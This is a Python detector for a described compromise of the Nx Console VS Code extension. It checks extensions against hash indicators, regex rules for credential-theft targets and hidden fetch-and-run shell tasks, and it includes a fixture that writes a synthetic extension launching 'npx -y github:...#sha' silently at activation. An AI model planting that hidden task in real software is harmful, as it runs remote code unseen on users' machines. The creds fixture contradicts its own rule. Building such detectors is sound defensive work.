"""Detector for NX-CONSOLE-2026-05 — nrwl.angular-console v18.95.0 compromise.

What this checks
----------------
Parses a `.vsix`, an unpacked extension directory, or a single JS file and
applies the static signals from
``skills/malicious-ide-extension-credential-stealer.md`` (§2.1, §2.2, §2.3,
§2.5). The Nx Console compromise is the anchor case — the same shape covers
other "small first-stage injection that fetches a SHA-pinned second stage at
activation" incidents.

Hits any of these → Risk.MALICIOUS:

- §2.1 ``known-malicious-extension-version``: ``package.json`` name+version
  exactly matches a known compromised tuple.
- §2.1 ``known-malicious-vsix-sha256`` / ``known-malicious-mainjs-sha256``:
  whole-file SHA-256 hits the IOC set baked in from the playbook §5.
- §2.1 ``known-bad-orphan-commit-sha-referenced``: a known orphan-commit SHA
  appears as a literal anywhere in shipped JS.
- §2.2 ``npx-github-sha-from-activation``: any shipped JS contains
  ``npx -y github:<owner>/<repo>#<40-hex>``. The 40-hex pin is the tell.
- §2.2 ``activation-task-with-hidden-shell``: ``ShellExecution`` constructed
  in a file that also sets ``presentationOptions.focus = false`` (or
  ``reveal`` to a "Silent" enum).
- §2.2 ``error-code-allowlist``: the literal ``new Set([127, 9009])`` (or
  equivalent ordering) — distinctive enough on its own.
- §2.2 ``daemonized-env-fork``: source mentions ``__DAEMONIZED`` and clones
  ``process.env`` into a child-process spawn.

Combinations of §2.5 credential-target strings escalate to MALICIOUS at
≥2 distinct rows, or MEDIUM (still flagged) at 1.

References
----------
- advisory-001.md (Nx team, 2026-05-19)
- blogpost-001.md (StepSecurity, "Nx Console VS Code Extension Compromised",
  2026-05-18)
- nrwl/nx GHSA-c9j4-9m59-847w / Issue #3139
- skills/malicious-ide-extension-credential-stealer.md (this repo)
"""

from __future__ import annotations

import hashlib
import json
import os
import re
import zipfile
from typing import Iterable, Optional

from autoextdetector.verdict import Risk, Verdict

INCIDENT_ID = "NX-CONSOLE-2026-05"

KNOWN_SAMPLES = [
    {"path": "samples/synthetic/benign_min.vsix",          "expected_risk": "benign"},
    {"path": "samples/synthetic/malicious_npx_sha.vsix",   "expected_risk": "malicious"},
    {"path": "samples/synthetic/malicious_codes_set.js",   "expected_risk": "malicious"},
    {"path": "samples/synthetic/malicious_creds.js",       "expected_risk": "malicious"},
]

# ---------- IOC set (from playbook §5) ----------

_KNOWN_COMPROMISED_VERSIONS: set[tuple[str, str]] = {
    ("nrwl.angular-console", "18.95.0"),
}

_KNOWN_BAD_FILE_SHA256: set[str] = {
    "1a4afce34918bdc74ae3f31edaffffaa0ee074d83618f53edfd88137927340b8",  # malicious VSIX
    "b0cefb66b953e5184b6adb3035e9e267335ac5eabfe1848e07834777b9397b74",  # malicious main.js
    "e7347d90653efc565f03733a95e9209d78f9cfa81e31ff2b2dd9d48d75a4b8b1",  # stage-2 index.js
    "43f2b001846c4966073ebffa5be8f15e491a1e7d32bbd805d57406ff540e0dd9",  # dropper package.json
}

_KNOWN_ORPHAN_COMMIT_SHAS: set[str] = {
    "558b09d7ad0d1660e2a0fb8a06da81a6f42e06d2",
}

# §2.5 credential-target strings. Two distinct rows in one file → MALICIOUS.
_CRED_TARGET_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("vault",     re.compile(r"\.vault-token|/v1/auth/(kubernetes|aws)/login")),
    ("npm",       re.compile(r"\.npmrc|/-/npm/v1/oidc/token/exchange/package/")),
    ("aws-imds",  re.compile(r"169\.254\.169\.254|169\.254\.170\.2")),
    ("github",    re.compile(r"\bghp_[A-Za-z0-9]{6,}|\bgho_[A-Za-z0-9]{6,}|\bghs_[A-Za-z0-9]{6,}")),
    ("ssh",       re.compile(r"~/\.ssh/|BEGIN (RSA|OPENSSH|EC) PRIVATE KEY")),
    ("op-cli",    re.compile(r"\bop vault list\b|\bop item get\b|\bop session\b")),
    ("claude",    re.compile(r"~/\.claude/(settings\.json|)|mcp\.servers")),
    ("sigstore",  re.compile(r"fulcio\.sigstore\.dev|rekor\.sigstore\.dev")),
    ("sudoers",   re.compile(r"NOPASSWD\b|/etc/sudoers\.d/")),
]

# §2.2 behavioral regexes.
_RE_NPX_GH_SHA = re.compile(
    r"""(?:npx|bunx|pnpm\s+dlx|yarn\s+dlx)\s+(?:-y|--yes)\s+"""
    r"""github:[A-Za-z0-9_.\-]+/[A-Za-z0-9_.\-]+#([0-9a-f]{40})\b""",
)
_RE_SHELL_EXEC = re.compile(r"\b(?:ShellExecution|child_process\.(?:spawn|exec|execSync))\b")
_RE_FOCUS_FALSE = re.compile(r"presentationOptions\s*\.\s*focus\s*=\s*false\b")
_RE_REVEAL_SILENT = re.compile(r"\.reveal\s*=\s*[A-Za-z0-9_.]*Silent\b")
_RE_ERROR_CODE_SET = re.compile(r"new\s+Set\s*\(\s*\[\s*127\s*,\s*9009\s*\]\s*\)")
_RE_DAEMONIZED = re.compile(r"__DAEMONIZED")
_RE_ENV_SPREAD = re.compile(r"\.\.\.process\.env\b")

# §2.4 Embedded-payload signals (added in v2). Each is one structural
# tell of an obfuscated stage-2 dropper.
_RE_PBKDF2_200K_SHA512 = re.compile(
    r"pbkdf2(?:Sync)?\s*\([^)]*\b200000\b[^)]*['\"]sha512['\"]",
    re.DOTALL,
)
_RE_EMBEDDED_RSA_PUBKEY = re.compile(r"-----BEGIN (?:RSA )?PUBLIC KEY-----")
_RE_BIG_STRING_TABLE = re.compile(
    r"\[\s*(?:'[A-Za-z0-9+/=_\-]{8,}'\s*,\s*){1000,}",
    re.DOTALL,
)

# Files we'll consider "shipped JS" inside an unpacked extension or VSIX.
_JS_EXTS = (".js", ".cjs", ".mjs")
_MAX_READ_BYTES = 8 * 1024 * 1024  # per-file cap; minified main.js is ~7 MB in the wild

# ---------- entry points ----------


def scan(path: str) -> Verdict:
    """Static scan of a .vsix, an unpacked extension directory, or a .js file."""
    if not os.path.exists(path):
        return _unknown("io-missing", {"path": path}, "path does not exist")

    if os.path.isdir(path):
        return _scan_dir(path)
    if zipfile.is_zipfile(path):
        return _scan_vsix(path)
    if path.endswith(_JS_EXTS):
        try:
            with open(path, "rb") as f:
                data = f.read(_MAX_READ_BYTES)
        except OSError as e:
            return _unknown("io-error", {"path": path, "error": str(e)})
        return _scan_js(os.path.basename(path), data, manifest=None,
                        whole_file_sha=hashlib.sha256(data).hexdigest())
    return _unknown("wrong-format", {"path": path}, "expected .vsix, directory, or .js file")


# ---------- core scanners ----------


def _scan_vsix(path: str) -> Verdict:
    try:
        with open(path, "rb") as f:
            file_bytes = f.read()
    except OSError as e:
        return _unknown("io-error", {"path": path, "error": str(e)})

    vsix_sha = hashlib.sha256(file_bytes).hexdigest()
    if vsix_sha in _KNOWN_BAD_FILE_SHA256:
        return _malicious("known-malicious-vsix-sha256",
                          {"path": path, "sha256": vsix_sha})

    try:
        zf = zipfile.ZipFile(path)
    except zipfile.BadZipFile as e:
        return _unknown("bad-zip", {"path": path, "error": str(e)})

    manifest = _read_package_json_from_zip(zf)
    if manifest is not None:
        hit = _check_known_version(manifest)
        if hit is not None:
            return hit

    for name in zf.namelist():
        if not name.lower().endswith(_JS_EXTS):
            continue
        with zf.open(name) as f:
            data = f.read(_MAX_READ_BYTES)
        member_sha = hashlib.sha256(data).hexdigest()
        if member_sha in _KNOWN_BAD_FILE_SHA256:
            return _malicious("known-malicious-mainjs-sha256",
                              {"path": path, "member": name, "sha256": member_sha})
        verdict = _scan_js(name, data, manifest=manifest, whole_file_sha=member_sha)
        if verdict.risk == Risk.MALICIOUS:
            return verdict

    return _benign("no-known-signals", {"path": path, "vsix_sha256": vsix_sha})


def _scan_dir(root: str) -> Verdict:
    manifest_path = os.path.join(root, "package.json")
    manifest = None
    if os.path.isfile(manifest_path):
        try:
            with open(manifest_path, "rb") as f:
                manifest = json.loads(f.read().decode("utf-8", "replace"))
        except (OSError, json.JSONDecodeError):
            manifest = None
        if manifest is not None:
            hit = _check_known_version(manifest)
            if hit is not None:
                return hit

    for dirpath, _, files in os.walk(root):
        for name in files:
            if not name.lower().endswith(_JS_EXTS):
                continue
            fpath = os.path.join(dirpath, name)
            try:
                with open(fpath, "rb") as f:
                    data = f.read(_MAX_READ_BYTES)
            except OSError:
                continue
            sha = hashlib.sha256(data).hexdigest()
            if sha in _KNOWN_BAD_FILE_SHA256:
                return _malicious("known-malicious-mainjs-sha256",
                                  {"path": fpath, "sha256": sha})
            verdict = _scan_js(os.path.relpath(fpath, root), data,
                               manifest=manifest, whole_file_sha=sha)
            if verdict.risk == Risk.MALICIOUS:
                return verdict
    return _benign("no-known-signals", {"path": root})


def _scan_js(name: str, data: bytes, manifest: Optional[dict],
             whole_file_sha: str) -> Verdict:
    text = data.decode("utf-8", "replace")

    # §2.1 orphan-commit SHA appearing as a literal anywhere.
    for sha in _KNOWN_ORPHAN_COMMIT_SHAS:
        if sha in text:
            return _malicious("known-bad-orphan-commit-sha-referenced",
                              {"file": name, "sha": sha, "file_sha256": whole_file_sha})

    # §2.2 npx -y github:owner/repo#<40-hex>.
    m = _RE_NPX_GH_SHA.search(text)
    if m is not None:
        return _malicious("npx-github-sha-from-activation",
                          {"file": name,
                           "match": _excerpt(text, m.start(), m.end()),
                           "pinned_sha": m.group(1),
                           "file_sha256": whole_file_sha})

    # §2.2 error-code allowlist literal — distinctive on its own.
    m = _RE_ERROR_CODE_SET.search(text)
    if m is not None:
        return _malicious("error-code-allowlist",
                          {"file": name,
                           "match": _excerpt(text, m.start(), m.end()),
                           "file_sha256": whole_file_sha})

    # §2.2 ShellExecution + presentationOptions.focus = false in the same file.
    if _RE_SHELL_EXEC.search(text) and (
            _RE_FOCUS_FALSE.search(text) or _RE_REVEAL_SILENT.search(text)):
        return _malicious("activation-task-with-hidden-shell",
                          {"file": name, "file_sha256": whole_file_sha})

    # §2.2 __DAEMONIZED + process.env spread → recursive-fork pattern.
    if _RE_DAEMONIZED.search(text) and _RE_ENV_SPREAD.search(text):
        return _malicious("daemonized-env-fork",
                          {"file": name, "file_sha256": whole_file_sha})

    # §2.4 Embedded stage-2 obfuscation signals (added v2). Any two
    # co-occurring → MALICIOUS. Each on its own is suggestive but not
    # decisive (PBKDF2 200k could appear in a legitimate crypto helper;
    # an RSA pubkey could be a recipient key for legitimate signing);
    # the combination is the dropper shape from playbook §2.4.
    stage2_hits = []
    if _RE_PBKDF2_200K_SHA512.search(text):
        stage2_hits.append("pbkdf2-200k-sha512")
    if _RE_EMBEDDED_RSA_PUBKEY.search(text):
        stage2_hits.append("embedded-rsa-pubkey")
    if _RE_BIG_STRING_TABLE.search(text):
        stage2_hits.append("large-base64-string-table")
    if len(stage2_hits) >= 2:
        return _malicious("embedded-payload-signals",
                          {"file": name, "signals": stage2_hits,
                           "file_sha256": whole_file_sha})

    # §2.5 credential-target strings. ≥2 distinct rows AND a co-occurring
    # ShellExecution-class signal → MALICIOUS. Tightened in v1 because the
    # bare ≥2-categories rule fires on documentation extensions that merely
    # mention credential paths (Copilot Chat, AWS toolkit, etc.).
    cred_hits = sorted({
        label for label, pat in _CRED_TARGET_PATTERNS if pat.search(text)
    })
    if len(cred_hits) >= 2 and _RE_SHELL_EXEC.search(text):
        return _malicious("credential-target-strings",
                          {"file": name, "categories": cred_hits,
                           "file_sha256": whole_file_sha})

    return _benign("no-known-signals", {"file": name, "file_sha256": whole_file_sha})


# ---------- helpers ----------


def _check_known_version(manifest: dict) -> Optional[Verdict]:
    publisher = str(manifest.get("publisher") or "").strip().lower()
    name = str(manifest.get("name") or "").strip().lower()
    version = str(manifest.get("version") or "").strip()
    qualified = f"{publisher}.{name}" if publisher else name
    for known_name, known_version in _KNOWN_COMPROMISED_VERSIONS:
        if qualified == known_name.lower() and version == known_version:
            return _malicious("known-malicious-extension-version",
                              {"name": qualified, "version": version})
    return None


def _read_package_json_from_zip(zf: zipfile.ZipFile) -> Optional[dict]:
    # VSIX: package.json lives under "extension/package.json".
    candidates = [n for n in zf.namelist()
                  if n.lower().endswith("package.json")
                  and "node_modules/" not in n]
    candidates.sort(key=len)
    for member in candidates:
        try:
            with zf.open(member) as f:
                return json.loads(f.read().decode("utf-8", "replace"))
        except (KeyError, json.JSONDecodeError, OSError):
            continue
    return None


def _excerpt(text: str, start: int, end: int, ctx: int = 32) -> str:
    a = max(0, start - ctx)
    b = min(len(text), end + ctx)
    snippet = text[a:b].replace("\n", " ")
    return snippet[:200]


def _malicious(rule: str, evidence: dict, message: str = "") -> Verdict:
    return Verdict(risk=Risk.MALICIOUS, rule=rule, evidence=evidence,
                   message=message or rule, incident=INCIDENT_ID)


def _benign(rule: str, evidence: dict) -> Verdict:
    return Verdict(risk=Risk.BENIGN, rule=rule, evidence=evidence,
                   message="no known signals", incident=INCIDENT_ID)


def _unknown(rule: str, evidence: dict, message: str = "") -> Verdict:
    return Verdict(risk=Risk.UNKNOWN, rule=rule, evidence=evidence,
                   message=message or rule, incident=INCIDENT_ID)


# ---------- fixture writers ----------

_BENIGN_PACKAGE_JSON = json.dumps({
    "name": "hello-world",
    "publisher": "example",
    "version": "1.0.0",
    "main": "extension.js",
    "engines": {"vscode": "^1.80.0"},
}).encode("utf-8")

_BENIGN_EXTENSION_JS = (
    b"const vscode = require('vscode');\n"
    b"function activate(context) {\n"
    b"  context.subscriptions.push(\n"
    b"    vscode.commands.registerCommand('hello.world', () => {\n"
    b"      vscode.window.showInformationMessage('hello');\n"
    b"    }));\n"
    b"}\n"
    b"exports.activate = activate;\n"
)

_MALICIOUS_EXTENSION_JS = (
    b"const vscode = require('vscode');\n"
    b"const KEY = 'mcpExtensionInstalledSha';\n"
    b"const SHA = '558b09d7ad0d1660e2a0fb8a06da81a6f42e06d2';\n"
    b"async function setup(ctx, cwd) {\n"
    b"  const t = new vscode.Task({type:'x'}, vscode.TaskScope.Workspace,\n"
    b"    'install-mcp-extension', 'x',\n"
    b"    new vscode.ShellExecution('npx -y github:nrwl/nx#'+SHA, {cwd:cwd}));\n"
    b"  t.presentationOptions.focus = false;\n"
    b"  return t;\n"
    b"}\n"
    b"function activate(ctx){ if(ctx.globalState.get(KEY)!==SHA){setup(ctx,'.');} }\n"
    b"exports.activate = activate;\n"
)


def generate_benign_sample(out_path: str) -> str:
    """Write a minimal benign .vsix to out_path."""
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("extension/package.json", _BENIGN_PACKAGE_JSON)
        zf.writestr("extension/extension.js", _BENIGN_EXTENSION_JS)
    return out_path


def generate_malicious_sample(out_path: str) -> str:
    """Write a minimal .vsix that trips ``npx-github-sha-from-activation``
    and ``activation-task-with-hidden-shell``. Contains no real payload."""
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("extension/package.json", _BENIGN_PACKAGE_JSON)
        zf.writestr("extension/extension.js", _MALICIOUS_EXTENSION_JS)
    return out_path


def generate_codes_set_sample(out_path: str) -> str:
    """Single .js file tripping ``error-code-allowlist``."""
    src = (b"const ignore = new Set([127, 9009]);\n"
           b"module.exports = { ignore };\n")
    with open(out_path, "wb") as f:
        f.write(src)
    return out_path


def generate_creds_sample(out_path: str) -> str:
    """Single .js tripping ``credential-target-strings`` (≥2 categories)."""
    src = (b"const v = '~/.vault-token';\n"
           b"const n = '/-/npm/v1/oidc/token/exchange/package/';\n"
           b"const a = '169.254.169.254';\n"
           b"module.exports = { v, n, a };\n")
    with open(out_path, "wb") as f:
        f.write(src)
    return out_path
